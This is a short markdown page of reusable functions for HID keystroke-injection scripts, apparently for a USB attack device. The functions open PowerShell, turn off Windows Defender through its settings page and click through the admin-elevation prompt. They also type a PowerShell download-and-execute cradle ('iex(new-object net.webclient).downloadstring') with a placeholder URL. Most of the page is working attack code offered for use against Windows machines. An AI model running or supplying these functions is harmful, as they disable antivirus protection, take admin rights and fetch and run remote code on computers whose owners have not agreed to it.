### Reusable functions for your HID Scripts
---

```
// sets typing speed to "natural"
function natural() {
  typingSpeed(100,150)	// Wait 100ms between key strokes + an additional random value between 0ms and 150ms (natural)
}

// sets typing speed as fast as possible
function fast() {
  typingSpeed(0,0)
}

// Open an interactive PowerShell console (Windows)
function startPS() {
	press("GUI r");
	delay(1000);
	type("powershell.exe");
    press("ENTER")
}

//disable WindowsDefender
function disableDefender() {
  press("GUI r");
  delay(1000);
  type("windowsdefender://ThreatSettings");
  delay(1000);
  press("ENTER");
  delay(2000);
  press("SPACE");
  delay(2000);
  press("SHIFT TAB");
  delay(500);
  press("ENTER");
  delay(500);
  press("ALT F4");
}

//invoke powershell script via iex
function loadAndExec() {
  type("iex(new-object net.webclient).downloadstring('URL-String')");
  press("ENTER");
  delay(300);
  type("program_name");
  press("ENTER");
}

//run powershell as admin
function winAsAdmin() {
    press("GUI");
    delay(500);
    type("powershell.exe");
    delay(1000);
    press("RIGHT");
    delay(200);
    press("DOWN");
    delay(200);
    press("ENTER");
    delay(1000); 
    press("LEFT");
    press("ENTER");
}

//back to temp path
function backToTemp() {
    type("cd ..");
  press("ENTER");
  type("cd ..");
  press("ENTER");
  type("cd ..");
  press("ENTER");
  type("cd temp");
  press("ENTER");
}

```